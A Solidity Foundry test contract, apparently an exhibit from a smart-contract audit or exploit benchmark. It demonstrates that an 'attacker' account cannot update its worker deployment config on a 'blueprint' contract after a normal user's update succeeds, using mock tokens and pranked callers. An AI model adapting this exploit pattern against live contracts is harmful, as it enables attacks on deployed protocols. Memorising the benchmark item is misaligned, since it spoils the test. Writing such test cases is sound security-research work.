// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L03_r1 is ExhibitHarness {
    address constant USER1 = address(0x1001);
    address constant ATTACKER = address(0x2002);
    bytes32 constant PROJ1 = bytes32(uint256(1));
    bytes32 constant PROJ2 = bytes32(uint256(2));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));
        _victim(ATTACKER);
        _attacker(ATTACKER);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        bytes32 req1 = _createNormalRequest();
        bytes memory updateData1 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), PROJ1, req1, "config1"
        );
        vm.prank(USER1);
        (bool okBefore,) = _probe("updateConfig", address(blueprint), updateData1);
        assertTrue(okBefore, "before probe failed");

        vm.prank(ATTACKER);
        bytes32 req2 = blueprint.createProjectIDAndPrivateDeploymentRequest(
            PROJ2, "proposal2", workerAddress, "url2"
        );

        bytes memory updateData2 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), PROJ2, req2, "config2"
        );
        vm.prank(ATTACKER);
        (bool okAfter,) = _probe("updateConfig", address(blueprint), updateData2);
        assertFalse(okAfter, "after probe succeeded unexpectedly");
    }

    function _createNormalRequest() private returns (bytes32) {
        vm.prank(USER1);
        return blueprint.createAgentWithToken(
            PROJ1, "proposal1", workerAddress, "url1", address(mockToken)
        );
    }
}
